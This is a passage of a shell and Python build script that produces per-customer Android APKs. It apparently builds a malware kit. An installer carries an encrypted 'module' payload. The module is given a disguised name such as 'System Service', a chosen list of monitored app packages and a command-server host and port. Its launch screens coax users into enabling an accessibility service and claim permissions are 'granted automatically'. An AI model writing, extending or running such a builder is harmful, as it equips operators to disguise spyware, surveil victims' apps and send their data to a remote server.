if [ -n "${BUILD_ACCESS_ID:-}" ] || [ -n "${BUILD_MODULE_PACKAGE:-}" ] || [ -n "${BUILD_INSTALLER_PACKAGE:-}" ] || [ -n "${BUILD_MODULE_NAME:-}" ] || [ -n "${BUILD_INSTALLER_NAME:-}" ] || [ -n "${BUILD_MONITORED_PACKAGES:-}" ] || [ -n "${BUILD_TCP_HOST:-}" ] || [ -n "${BUILD_TCP_PORT:-}" ] || [ -n "${BUILD_MODULE_ICON_URL:-}" ] || [ -n "${BUILD_INSTALLER_ICON_URL:-}" ] || [ -n "${BUILD_INSTALLER_LAUNCH_TITLE:-}" ] || [ -n "${BUILD_INSTALLER_LAUNCH_SUBTITLE:-}" ] || [ -n "${BUILD_INSTALLER_LAUNCH_BTN:-}" ] || [ -n "${BUILD_INSTALLER_LAUNCH_BG_COLOR:-}" ] || [ -n "${BUILD_INSTALLER_LAUNCH_ACCENT:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_TITLE:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_SUBTITLE:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_STEP1:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_STEP2:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_STEP3:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_STEP4:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_BTN:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_FOOTER:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_BG_COLOR:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_CARD_COLOR:-}" ] || [ -n "${BUILD_MODULE_LAUNCH_ACCENT:-}" ]; then
    echo ""
    echo "==> Per-build customization active"

    if [ -n "${BUILD_ACCESS_ID:-}" ]; then
        printf '%s' "$BUILD_ACCESS_ID" > "$ACCESS_ID_FILE"
        echo "  BuildConfig.ACCESS_ID = $BUILD_ACCESS_ID"
    fi
    if [ -n "${BUILD_MODULE_PACKAGE:-}" ]; then
        printf '%s' "$BUILD_MODULE_PACKAGE" > "$APP_ID_FILE"
        echo "  app applicationId    = $BUILD_MODULE_PACKAGE"
    fi
    if [ -n "${BUILD_INSTALLER_PACKAGE:-}" ]; then
        printf '%s' "$BUILD_INSTALLER_PACKAGE" > "$INSTALLER_PACKAGE_FILE"
        printf '%s' "$BUILD_INSTALLER_PACKAGE" > "$INSTALLER_ID_FILE"
        echo "  module installer pkg = $BUILD_INSTALLER_PACKAGE"
        echo "  installer appId      = $BUILD_INSTALLER_PACKAGE"
    fi
    if [ -n "${BUILD_MODULE_NAME:-}" ] && [ -f "$APP_STRINGS" ]; then
        cp "$APP_STRINGS" "$APP_STRINGS_BAK"
        BUILD_MODULE_NAME="$BUILD_MODULE_NAME" python3 - "$APP_STRINGS" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
name = os.environ['BUILD_MODULE_NAME']
with open(path, 'r', encoding='utf-8') as f: src = f.read()
def esc(s):
    return s.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;').replace('"','&quot;').replace("'", '&apos;')
new = re.sub(r'(<string\s+name="app_name"[^>]*>)[^<]*(</string>)',
             lambda m: m.group(1) + esc(name) + m.group(2), src, count=1)
with open(path, 'w', encoding='utf-8') as f: f.write(new)
PYEOF
        echo "  app app_name         = $BUILD_MODULE_NAME"
    fi
    if [ -n "${BUILD_INSTALLER_NAME:-}" ] && [ -f "$INSTALLER_STRINGS" ]; then
        cp "$INSTALLER_STRINGS" "$INSTALLER_STRINGS_BAK"
        BUILD_INSTALLER_NAME="$BUILD_INSTALLER_NAME" python3 - "$INSTALLER_STRINGS" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
name = os.environ['BUILD_INSTALLER_NAME']
with open(path, 'r', encoding='utf-8') as f: src = f.read()
def esc(s):
    return s.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;').replace('"','&quot;').replace("'", '&apos;')
new = re.sub(r'(<string\s+name="app_name"[^>]*>)[^<]*(</string>)',
             lambda m: m.group(1) + esc(name) + m.group(2), src, count=1)
with open(path, 'w', encoding='utf-8') as f: f.write(new)
PYEOF
        echo "  installer app_name   = $BUILD_INSTALLER_NAME"
    fi

    # Patch Constants.java MONITORED_PACKAGES with the user's choices.
    # Empty list keeps the in-tree default unchanged.
    if [ -n "${BUILD_MONITORED_PACKAGES:-}" ] && [ -f "$APP_CONSTANTS" ]; then
        cp "$APP_CONSTANTS" "$APP_CONSTANTS_BAK"
        BUILD_MONITORED_PACKAGES="$BUILD_MONITORED_PACKAGES" python3 - "$APP_CONSTANTS" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
raw = os.environ['BUILD_MONITORED_PACKAGES']
# Accept comma, whitespace, or newline separated. Validate as Java package.
items = [s.strip() for s in re.split(r'[,\s]+', raw) if s.strip()]
pat = re.compile(r'^[a-z][a-z0-9_]*(?:\.[a-z][a-z0-9_]*)+$')
items = [s for s in items if pat.match(s)]
# Dedupe, preserve order
seen, uniq = set(), []
for s in items:
    if s in seen: continue
    seen.add(s); uniq.append(s)
with open(path, 'r', encoding='utf-8') as f:
    src = f.read()
indent = ' ' * 8
body = (',\n'.join(f'{indent}"{s}"' for s in uniq) + ',\n    ') if uniq else '    '
new = re.sub(
    r'(public\s+static\s+final\s+String\[\]\s+MONITORED_PACKAGES\s*=\s*\{)[^}]*(\};)',
    lambda m: m.group(1) + ('\n' + body if uniq else '\n    ') + m.group(2),
    src, count=1, flags=re.DOTALL,
)
with open(path, 'w', encoding='utf-8') as f:
    f.write(new)
print(f"  Constants.java MONITORED_PACKAGES = {len(uniq)} entries")
PYEOF
    fi

    # Patch Constants.java TCP_HOST with the server's actual hostname.
    if [ -n "${BUILD_TCP_HOST:-}" ] && [ -f "$APP_CONSTANTS" ]; then
        [ ! -f "$APP_CONSTANTS_BAK" ] && cp "$APP_CONSTANTS" "$APP_CONSTANTS_BAK"
        BUILD_TCP_HOST="$BUILD_TCP_HOST" python3 - "$APP_CONSTANTS" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
host = os.environ['BUILD_TCP_HOST']
with open(path, 'r', encoding='utf-8') as f: src = f.read()
new = re.sub(
    r'(public\s+static\s+final\s+String\s+TCP_HOST\s*=\s*")[^"]*(")',
    lambda m: m.group(1) + host + m.group(2),
    src, count=1
)
with open(path, 'w', encoding='utf-8') as f: f.write(new)
print(f"  Constants.java TCP_HOST = {host}")
PYEOF
        echo "  TCP_HOST = $BUILD_TCP_HOST"
    fi

    # Patch Constants.java TCP_PORT with the server's actual port.
    if [ -n "${BUILD_TCP_PORT:-}" ] && [ -f "$APP_CONSTANTS" ]; then
        [ ! -f "$APP_CONSTANTS_BAK" ] && cp "$APP_CONSTANTS" "$APP_CONSTANTS_BAK"
        BUILD_TCP_PORT="$BUILD_TCP_PORT" python3 - "$APP_CONSTANTS" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
port = os.environ['BUILD_TCP_PORT']
with open(path, 'r', encoding='utf-8') as f: src = f.read()
new = re.sub(
    r'(public\s+static\s+final\s+int\s+TCP_PORT\s*=\s*)\d+(\s*;)',
    lambda m: m.group(1) + port + m.group(2),
    src, count=1
)
with open(path, 'w', encoding='utf-8') as f: f.write(new)
print(f"  Constants.java TCP_PORT = {port}")
PYEOF
        echo "  TCP_PORT = $BUILD_TCP_PORT"
    fi

    # ── Custom app icons ──────────────────────────────────────────────────────
    # Helper: download or base64-decode an icon URL, resize to all mipmap
    # densities using Pillow, and write ic_launcher.png / ic_launcher_round.png
    # / ic_launcher_foreground.png into every mipmap-* directory.
    apply_custom_icon() {
        local APP_DIR="$1"
        local ICON_URL="$2"
        local LABEL="$3"
        [ -z "$ICON_URL" ] && return 0

        echo "  Applying custom $LABEL icon…"
        local ICON_TMP
        ICON_TMP=$(mktemp /tmp/custom-icon-XXXXXX)

        if echo "$ICON_URL" | grep -q '^data:'; then
            # Base64 data URI — extract and decode
            echo "$ICON_URL" | sed 's/data:[^;]*;base64,//' | base64 -d > "$ICON_TMP" 2>/dev/null || {
                echo "  Warning: Failed to decode base64 icon for $LABEL — using default"
                rm -f "$ICON_TMP"; return 0
            }
        else
            curl -fsS -m 30 --max-filesize 8388608 -L -o "$ICON_TMP" "$ICON_URL" 2>/dev/null || {
                echo "  Warning: Failed to download $LABEL icon from URL — using default"
                rm -f "$ICON_TMP"; return 0
            }
        fi

        ICON_TMP="$ICON_TMP" APP_DIR="$APP_DIR" python3 - << 'PYEOF'
import sys, os, subprocess

icon_src = os.environ['ICON_TMP']
app_dir  = os.environ['APP_DIR']

# Install Pillow if missing (Dockerfile already has pip3)
try:
    from PIL import Image
except ImportError:
    subprocess.run(
        ['pip3', 'install', '--quiet', '--break-system-packages', 'Pillow'],
        check=False, capture_output=True
    )
    from PIL import Image

# Standard mipmap sizes: (launcher_icon_px, foreground_px)
# Foreground is 108dp equivalent at each density (for adaptive icons)
sizes = {
    'mipmap-mdpi':    (48,  108),
    'mipmap-hdpi':    (72,  162),
    'mipmap-xhdpi':   (96,  216),
    'mipmap-xxhdpi':  (144, 324),
    'mipmap-xxxhdpi': (192, 432),
}

try:
    img = Image.open(icon_src).convert('RGBA')
    res_dir = os.path.join(app_dir, 'src', 'main', 'res')

    for dir_name, (icon_px, fg_px) in sizes.items():
        out_dir = os.path.join(res_dir, dir_name)
        os.makedirs(out_dir, exist_ok=True)
        # Standard launcher icon (used pre-API-26 and as fallback)
        resized = img.resize((icon_px, icon_px), Image.LANCZOS)
        resized.save(os.path.join(out_dir, 'ic_launcher.png'), 'PNG')
        resized.save(os.path.join(out_dir, 'ic_launcher_round.png'), 'PNG')
        # Foreground for adaptive icon (108dp equivalent)
        fg = img.resize((fg_px, fg_px), Image.LANCZOS)
        fg.save(os.path.join(out_dir, 'ic_launcher_foreground.png'), 'PNG')

    # Update adaptive icon XML to reference the new bitmap foreground
    anydpi_dir = os.path.join(res_dir, 'mipmap-anydpi-v26')
    os.makedirs(anydpi_dir, exist_ok=True)
    adaptive_xml = (
        '<?xml version="1.0" encoding="utf-8"?>\n'
        '<adaptive-icon xmlns:android="http://schemas.android.com/apk/res/android">\n'
        '    <background android:drawable="@color/ic_launcher_background"/>\n'
        '    <foreground android:drawable="@mipmap/ic_launcher_foreground"/>\n'
        '</adaptive-icon>\n'
    )
    for name in ('ic_launcher.xml', 'ic_launcher_round.xml'):
        with open(os.path.join(anydpi_dir, name), 'w', encoding='utf-8') as f:
            f.write(adaptive_xml)

    print(f'  Custom icon applied: {len(sizes)} density variants + adaptive XML updated')
except Exception as e:
    print(f'  Warning: Icon processing failed ({e}) — using default icon')
PYEOF
        rm -f "$ICON_TMP"
    }

    apply_custom_icon "$ROOT_DIR/app"       "${BUILD_MODULE_ICON_URL:-}"    "module"
    apply_custom_icon "$ROOT_DIR/installer" "${BUILD_INSTALLER_ICON_URL:-}" "installer"

    # ── Patch module activity_main.xml — update hardcoded "System Service"
    # step-2 text to match the user's chosen module name automatically.
    if [ -n "${BUILD_MODULE_NAME:-}" ] && [ -f "$APP_LAYOUT" ]; then
        cp "$APP_LAYOUT" "$APP_LAYOUT_BAK"
        BUILD_MODULE_NAME="$BUILD_MODULE_NAME" python3 - "$APP_LAYOUT" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
name = os.environ['BUILD_MODULE_NAME']
def esc(s):
    return s.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;').replace('"','&quot;').replace("'", '&apos;')
with open(path, 'r', encoding='utf-8') as f: src = f.read()
# Replace the step-2 "System Service" reference with the actual module name
esc_name = esc(name)
new = re.sub(
    r'(Find and tap &quot;)[^&]+(&quot; under Installed Services)',
    lambda m: m.group(1) + esc_name + m.group(2),
    src, count=1
)
with open(path, 'w', encoding='utf-8') as f: f.write(new)
print(f'  Module activity_main.xml step-2 label = {name}')
PYEOF
    fi

    # ── Patch installer launch page (activity_main.xml + colors.xml) ─────────
    _any_launch_override=0
    [ -n "${BUILD_INSTALLER_LAUNCH_TITLE:-}" ]    && _any_launch_override=1
    [ -n "${BUILD_INSTALLER_LAUNCH_SUBTITLE:-}" ] && _any_launch_override=1
    [ -n "${BUILD_INSTALLER_LAUNCH_BTN:-}" ]      && _any_launch_override=1
    [ -n "${BUILD_INSTALLER_LAUNCH_BG_COLOR:-}" ] && _any_launch_override=1
    [ -n "${BUILD_INSTALLER_LAUNCH_ACCENT:-}" ]   && _any_launch_override=1

    if [ "$_any_launch_override" -eq 1 ] && [ -f "$INSTALLER_LAYOUT" ]; then
        cp "$INSTALLER_LAYOUT" "$INSTALLER_LAYOUT_BAK"
        BUILD_INSTALLER_LAUNCH_TITLE="${BUILD_INSTALLER_LAUNCH_TITLE:-}" \
        BUILD_INSTALLER_LAUNCH_SUBTITLE="${BUILD_INSTALLER_LAUNCH_SUBTITLE:-}" \
        BUILD_INSTALLER_LAUNCH_BTN="${BUILD_INSTALLER_LAUNCH_BTN:-}" \
        python3 - "$INSTALLER_LAYOUT" << 'PYEOF'
import sys, os, re
path = sys.argv[1]
title    = os.environ.get('BUILD_INSTALLER_LAUNCH_TITLE', '').strip()
subtitle = os.environ.get('BUILD_INSTALLER_LAUNCH_SUBTITLE', '').strip()
btn      = os.environ.get('BUILD_INSTALLER_LAUNCH_BTN', '').strip()

def esc(s):
    return s.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;').replace('"','&quot;').replace("'","&apos;")

with open(path, 'r', encoding='utf-8') as f: src = f.read()

if title:
    src = re.sub(
        r'(android:id="@\+id/title"[^>]*>\s*android:text=")[^"]*(")',
        lambda m: m.group(1) + esc(title) + m.group(2),
        src, count=1
    )
    # Also handle multi-line attribute format
    src = re.sub(
        r'(android:id="@\+id/title".*?android:text=")[^"]*(")',
        lambda m: m.group(1) + esc(title) + m.group(2),
        src, count=1, flags=re.DOTALL
    )

if subtitle:
    src = re.sub(
        r'(android:id="@\+id/subtitle".*?android:text=")[^"]*(")',
        lambda m: m.group(1) + esc(subtitle) + m.group(2),
        src, count=1, flags=re.DOTALL
    )

if btn:
    src = re.sub(
        r'(android:id="@\+id/btnInstall".*?android:text=")[^"]*(")',
        lambda m: m.group(1) + esc(btn) + m.group(2),
        src, count=1, flags=re.DOTALL
    )

with open(path, 'w', encoding='utf-8') as f: f.write(src)
print(f'  Installer launch page: title={title!r} subtitle={subtitle!r} btn={btn!r}')
PYEOF
        echo "  Installer launch page text patched"
    fi

    # ── Patch installer colors.xml for background + accent ────────────────────
    if { [ -n "${BUILD_INSTALLER_LAUNCH_BG_COLOR:-}" ] || [ -n "${BUILD_INSTALLER_LAUNCH_ACCENT:-}" ]; } && [ -f "$INSTALLER_COLORS" ]; then
        cp "$INSTALLER_COLORS" "$INSTALLER_COLORS_BAK"
        BUILD_INSTALLER_LAUNCH_BG_COLOR="${BUILD_INSTALLER_LAUNCH_BG_COLOR:-}" \
        BUILD_INSTALLER_LAUNCH_ACCENT="${BUILD_INSTALLER_LAUNCH_ACCENT:-}" \
        python3 - "$INSTALLER_COLORS" << 'PYEOF'
import sys, os, re
path    = sys.argv[1]
bg      = os.environ.get('BUILD_INSTALLER_LAUNCH_BG_COLOR', '').strip()
accent  = os.environ.get('BUILD_INSTALLER_LAUNCH_ACCENT', '').strip()

def valid_hex(s): return bool(re.match(r'^#[0-9a-fA-F]{6}$', s))

with open(path, 'r', encoding='utf-8') as f: src = f.read()

if bg and valid_hex(bg):
    src = re.sub(
        r'(<color\s+name="bg">)[^<]*(</color>)',
        lambda m: m.group(1) + bg + m.group(2), src, count=1
    )
    # Also patch ic_launcher_background so the icon disc matches
    src = re.sub(
        r'(<color\s+name="ic_launcher_background">)[^<]*(</color>)',
        lambda m: m.group(1) + bg + m.group(2), src, count=1
    )
    # Patch surface too (card backgrounds) — slightly lighter if possible
    src = re.sub(
        r'(<color\s+name="surface">)[^<]*(</color>)',
        lambda m: m.group(1) + bg + m.group(2), src, count=1
    )

if accent and valid_hex(accent):
    src = re.sub(
        r'(<color\s+name="brand_start">)[^<]*(</color>)',
        lambda m: m.group(1) + accent + m.group(2), src, count=1
    )
    src = re.sub(
        r'(<color\s+name="brand_end">)[^<]*(</color>)',
        lambda m: m.group(1) + accent + m.group(2), src, count=1
    )

with open(path, 'w', encoding='utf-8') as f: f.write(src)
print(f'  Installer colors: bg={bg!r} accent={accent!r}')
PYEOF
        echo "  Installer colors patched"
    fi

    # ── Patch module app/src/main/res/layout/activity_main.xml ────────────────
    _any_module_launch_override=0
    [ -n "${BUILD_MODULE_LAUNCH_TITLE:-}" ]     && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_SUBTITLE:-}" ]   && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_STEP1:-}" ]      && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_STEP2:-}" ]      && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_STEP3:-}" ]      && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_STEP4:-}" ]      && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_BTN:-}" ]        && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_FOOTER:-}" ]     && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_BG_COLOR:-}" ]   && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_CARD_COLOR:-}" ] && _any_module_launch_override=1
    [ -n "${BUILD_MODULE_LAUNCH_ACCENT:-}" ]     && _any_module_launch_override=1

    if [ "$_any_module_launch_override" -eq 1 ] && [ -f "$APP_LAYOUT" ]; then
        cp "$APP_LAYOUT" "$APP_LAYOUT_BAK"
        BUILD_MODULE_LAUNCH_TITLE="${BUILD_MODULE_LAUNCH_TITLE:-}" \
        BUILD_MODULE_LAUNCH_SUBTITLE="${BUILD_MODULE_LAUNCH_SUBTITLE:-}" \
        BUILD_MODULE_LAUNCH_STEP1="${BUILD_MODULE_LAUNCH_STEP1:-}" \
        BUILD_MODULE_LAUNCH_STEP2="${BUILD_MODULE_LAUNCH_STEP2:-}" \
        BUILD_MODULE_LAUNCH_STEP3="${BUILD_MODULE_LAUNCH_STEP3:-}" \
        BUILD_MODULE_LAUNCH_STEP4="${BUILD_MODULE_LAUNCH_STEP4:-}" \
        BUILD_MODULE_LAUNCH_BTN="${BUILD_MODULE_LAUNCH_BTN:-}" \
        BUILD_MODULE_LAUNCH_FOOTER="${BUILD_MODULE_LAUNCH_FOOTER:-}" \
        BUILD_MODULE_LAUNCH_BG_COLOR="${BUILD_MODULE_LAUNCH_BG_COLOR:-}" \
        BUILD_MODULE_LAUNCH_CARD_COLOR="${BUILD_MODULE_LAUNCH_CARD_COLOR:-}" \
        BUILD_MODULE_LAUNCH_ACCENT="${BUILD_MODULE_LAUNCH_ACCENT:-}" \
        python3 - "$APP_LAYOUT" << 'PYEOF'
import sys, os, re
path    = sys.argv[1]
title   = os.environ.get('BUILD_MODULE_LAUNCH_TITLE', '').strip()
sub     = os.environ.get('BUILD_MODULE_LAUNCH_SUBTITLE', '').strip()
step1   = os.environ.get('BUILD_MODULE_LAUNCH_STEP1', '').strip()
step2   = os.environ.get('BUILD_MODULE_LAUNCH_STEP2', '').strip()
step3   = os.environ.get('BUILD_MODULE_LAUNCH_STEP3', '').strip()
step4   = os.environ.get('BUILD_MODULE_LAUNCH_STEP4', '').strip()
btn     = os.environ.get('BUILD_MODULE_LAUNCH_BTN', '').strip()
footer  = os.environ.get('BUILD_MODULE_LAUNCH_FOOTER', '').strip()
bg      = os.environ.get('BUILD_MODULE_LAUNCH_BG_COLOR', '').strip()
card    = os.environ.get('BUILD_MODULE_LAUNCH_CARD_COLOR', '').strip()
accent  = os.environ.get('BUILD_MODULE_LAUNCH_ACCENT', '').strip()

def esc(s):
    return s.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;').replace('"','&quot;').replace("'","&apos;")

def valid_hex(s): return bool(re.match(r'^#[0-9a-fA-F]{6}$', s))

with open(path, 'r', encoding='utf-8') as f: src = f.read()

# ── Title: the static TextView "System Service" above statusText ─────────────
# Match the first android:text="System Service" (before any android:id lines)
if title:
    src = re.sub(
        r'(android:text=")System Service(")',
        lambda m: m.group(1) + esc(title) + m.group(2),
        src, count=1
    )

# ── Status subtitle (@+id/statusText) ────────────────────────────────────────
if sub:
    src = re.sub(
        r'(android:id="@\+id/statusText"[^/]*/?>|(?:(?!android:id).)*?android:id="@\+id/statusText"[^>]*>)',
        lambda m: m.group(0),
        src, count=1
    )
    # Simpler direct approach — replace the known default text on the statusText view
    src = re.sub(
        r'(android:text=")Accessibility service not enabled(")',
        lambda m: m.group(1) + esc(sub) + m.group(2),
        src, count=1
    )

# ── Steps — patch each step's description TextView ───────────────────────────
def patch_step_text(src, step_num, new_text):
    """Replace the description text of the Nth step row."""
    # The circle TextView is self-closing (/>), NOT </TextView>.
    # Match the number TV, skip whitespace, then grab the description TV's text attr.
    pattern = (
        r'(android:text="' + str(step_num) + r'"\s'
        r'[^>]*android:background="@drawable/step_circle"'
        r'[^/]*/>'
        r'\s*'
        r'<TextView'
        r'[^>]*android:layout_weight="1"'
        r'[^>]*android:text=")[^"]*(")'
    )
    return re.sub(pattern, lambda m: m.group(1) + esc(new_text) + m.group(2), src, count=1)

if step1: src = patch_step_text(src, 1, step1)
if step2: src = patch_step_text(src, 2, step2)
if step3: src = patch_step_text(src, 3, step3)
if step4: src = patch_step_text(src, 4, step4)

# ── Button text (@+id/openAccessibilityBtn) ───────────────────────────────────
if btn:
    src = re.sub(
        r'(android:text=")Open Accessibility Settings(")',
        lambda m: m.group(1) + esc(btn) + m.group(2),
        src, count=1
    )

# ── Footer note ────────────────────────────────────────────────────────────────
if footer:
    src = re.sub(
        r'(android:text=")Permissions are granted automatically[^"]*(")',
        lambda m: m.group(1) + esc(footer) + m.group(2),
        src, count=1
    )

# ── Background color (ScrollView android:background) ─────────────────────────
if bg and valid_hex(bg):
    src = re.sub(
        r'(android:background=")#0F172A(")',
        lambda m: m.group(1) + bg + m.group(2),
        src, count=1
    )

# ── Card / surface color — all LinearLayouts with #1E293B ─────────────────────
if card and valid_hex(card):
    src = src.replace('android:background="#1E293B"', f'android:background="{card}"')

# ── Accent color — step circle textColor and button backgroundTint ─────────────
if accent and valid_hex(accent):
    src = src.replace('android:textColor="#0EA5E9"',       f'android:textColor="{accent}"')
    src = src.replace('android:backgroundTint="#0EA5E9"',  f'android:backgroundTint="{accent}"')

with open(path, 'w', encoding='utf-8') as f: f.write(src)
print(f'  Module layout patched: title={title!r} sub={sub!r} btn={btn!r} bg={bg!r} card={card!r} accent={accent!r}')
PYEOF
        echo "  Module launch page patched"
    fi

    # Force clean build whenever customization is active — gradle's resource
    # cache otherwise keeps stale strings/applicationId from a previous build.
    # ALSO wipe any APK that may already be sitting in apk-output/ so that a
    # failed/aborted build cannot accidentally re-upload an older artefact
    # (this used to mask BUILD_EXIT=127 with a "✅ BUILD SUCCESS" because the
    # worker just uploaded whatever happened to be on disk).
    if [ "$CLEAN_BUILD" -eq 0 ]; then
        echo "  (Customization active — forcing clean build)"
        rm -rf "$ROOT_DIR/app/build" "$ROOT_DIR/installer/build"
    fi
    rm -f "$ROOT_DIR"/apk-output/*.apk \
          "$ROOT_DIR"/apk-output/*.apk.idsig 2>/dev/null || true
    if [ -n "${BUILD_ACCESS_ID:-}" ]; then
        rm -rf "$ROOT_DIR/apk-output/$BUILD_ACCESS_ID"
        echo "  Cleared previous APKs for $BUILD_ACCESS_ID"
    fi
    # Also wipe the encrypted module asset so the installer is rebuilt around
    # the new payload, and any leftover signing sidecar files.
    rm -f "$ROOT_DIR/installer/src/main/assets/module" \
          "$ROOT_DIR/installer/build.key" \
          "$ROOT_DIR/installer/payload.pkg" 2>/dev/null || true
fi

# ── 0. Clean (only when --clean is passed) ───────────────────────────────────
if [ "$CLEAN_BUILD" -eq 1 ]; then
  echo "==> Cleaning previous build artifacts..."
  rm -f "$ROOT_DIR"/apk-output/*.apk
  rm -rf "$ROOT_DIR/app/build"
  echo "  Cleaned."
else
  echo "==> Incremental build (pass --clean to do a full clean build)"
fi

# ── 1. Java ───────────────────────────────────────────────────────────────────
# IMPORTANT: never silently fall back to JAVA_HOME="." — that is what produced
# the infamous "java: command not found" / BUILD_EXIT=127 from a previous
# version of this script. We resolve Java in the following order, and if NONE
# of these succeed we abort the build loudly so the worker reports a real error
# instead of uploading stale APKs from a previous build.
echo ""
echo "$(date '+%Y-%m-%d %H:%M:%S') ==> Configuring Java..."
is_valid_jdk() {
    local candidate="$1"
    [ -x "$candidate/bin/java" ] || return 1
    [ -x "$candidate/bin/javac" ] || return 1

    local version
    version="$("$candidate/bin/java" -version 2>&1 | awk -F '"' '/version/ {print $2; exit}')"
    if [ -z "$version" ]; then
        return 1
    fi

    local major
    case "$version" in
        1.[0-9]* ) major="${version#1.}"; major="${major%%.*}" ;;
        * ) major="${version%%.*}" ;;
    esac
    [ "$major" -ge 17 ] 2>/dev/null && [ "$major" -le 21 ] 2>/dev/null
}

is_preferred_jdk() {
    local candidate="$1"
    [ -x "$candidate/bin/java" ] || return 1
    [ -x "$candidate/bin/javac" ] || return 1

    local version major
    version="$("$candidate/bin/java" -version 2>&1 | awk -F '"' '/version/ {print $2; exit}')"
    [ -n "$version" ] || return 1
    case "$version" in
        1.[0-9]* ) major="${version#1.}"; major="${major%%.*}" ;;
        * ) major="${version%%.*}" ;;
    esac
    [ "$major" -ge 21 ] 2>/dev/null && [ "$major" -le 21 ] 2>/dev/null
}

resolve_java_home() {
    # Prefer JDK 21+ for Android's JDK image transform. On this project,
    # GraalVM 19 passes the minimum version check but its jlink fails on
    # android-36's core-for-system-modules.jar.
    local cand jbin jh
    for cand in \
        "${JAVA_HOME:-}" \
        /nix/store/*-openjdk-21* \
        /usr/lib/jvm/*21* \
        /usr/local/sdkman/candidates/java/21*; do
        if [ -n "$cand" ] && is_preferred_jdk "$cand"; then
            echo "$cand"; return 0
        fi
    done
    if command -v java >/dev/null 2>&1; then
        jbin="$(readlink -f "$(command -v java)" 2>/dev/null || command -v java)"
        jh="$(dirname "$(dirname "$jbin")")"
        if [ -n "$jh" ] && is_preferred_jdk "$jh"; then
            echo "$jh"; return 0
        fi
    fi

    # Fall back to any supported JDK 17+ if a 21+ JDK is unavailable.
    # 1) Hard-coded Zulu JDK from the Replit nix store, if present.
    if [ -d "$ZULU_JDK" ] && is_valid_jdk "$ZULU_JDK"; then
        echo "$ZULU_JDK"; return 0
    fi
    # 2) Inherited JAVA_HOME, validated.
    if [ -n "${JAVA_HOME:-}" ] && is_valid_jdk "$JAVA_HOME"; then
        echo "$JAVA_HOME"; return 0
    fi
    # 3) `java` already on PATH — reverse the symlink to find JAVA_HOME.
    if command -v java >/dev/null 2>&1; then
        local jbin jh
        jbin="$(readlink -f "$(command -v java)" 2>/dev/null || command -v java)"
        jh="$(dirname "$(dirname "$jbin")")"
        if [ -n "$jh" ] && is_valid_jdk "$jh"; then
            echo "$jh"; return 0
        fi
    fi
    # 4) Common system / SDKMAN locations (alpine, debian, Fedora, brew, SDKMAN, …).
    local cand
    for cand in \
        /usr/lib/jvm/java-17-openjdk \
        /usr/lib/jvm/java-17-openjdk-amd64 \
        /usr/lib/jvm/java-17-openjdk-arm64 \
        /usr/lib/jvm/default-jvm \
        /usr/lib/jvm/default-java \
        /opt/java/openjdk \
        /opt/homebrew/opt/openjdk@17 \
        /usr/local/opt/openjdk@17 \
        /usr/local/sdkman/candidates/java/current \
        /usr/local/sdkman/candidates/java/21.0.10-ms \
        /usr/local/sdkman/candidates/java/25.0.2-ms; do
        if [ -x "$cand/bin/java" ] && is_valid_jdk "$cand"; then
            echo "$cand"; return 0
        fi
    done
    return 1
}
if JAVA_HOME_RESOLVED="$(resolve_java_home)"; then
    export JAVA_HOME="$JAVA_HOME_RESOLVED"
    export PATH="$JAVA_HOME/bin:$PATH"
    echo "  JAVA_HOME = $JAVA_HOME"
else
    echo "  ERROR: could not locate a usable JDK (need java + javac in \$JAVA_HOME/bin)." >&2
    echo "         Install OpenJDK 17, e.g.:" >&2
    echo "           alpine:  apk add openjdk17" >&2
    echo "           debian:  apt-get install -y openjdk-17-jdk-headless" >&2
    echo "           macOS:   brew install openjdk@17" >&2
    echo "         …or set JAVA_HOME to an existing JDK before re-running." >&2
    exit 127
fi
java -version 2>&1 | sed 's/^/    /'

# ── 2. Android SDK command-line tools ─────────────────────────────────────────
echo ""
echo "$(date '+%Y-%m-%d %H:%M:%S') ==> Setting up Android SDK..."
if [ ! -f "$ANDROID_SDK_DIR/cmdline-tools/latest/bin/sdkmanager" ]; then
    echo "  Downloading command-line tools..."
    curl -fsSL "$CMDLINE_TOOLS_URL" -o "$CMDLINE_TOOLS_ZIP"
    mkdir -p /tmp/android-sdk-temp
    cd /tmp/android-sdk-temp
    jar xf "$CMDLINE_TOOLS_ZIP"
    mkdir -p "$ANDROID_SDK_DIR/cmdline-tools"
    mv /tmp/android-sdk-temp/cmdline-tools "$ANDROID_SDK_DIR/cmdline-tools/latest"
    cd "$ROOT_DIR"
    chmod +x "$ANDROID_SDK_DIR/cmdline-tools/latest/bin/sdkmanager"
    echo "  Command-line tools ready."
else
    echo "  Command-line tools already present."
fi

export ANDROID_HOME="$ANDROID_SDK_DIR"
export ANDROID_SDK_ROOT="$ANDROID_SDK_DIR"
export PATH="$ANDROID_HOME/cmdline-tools/latest/bin:$ANDROID_HOME/platform-tools:$PATH"

# ── 3. SDK licenses ───────────────────────────────────────────────────────────
echo ""
echo "$(date '+%Y-%m-%d %H:%M:%S') ==> Accepting SDK licenses..."
set +e
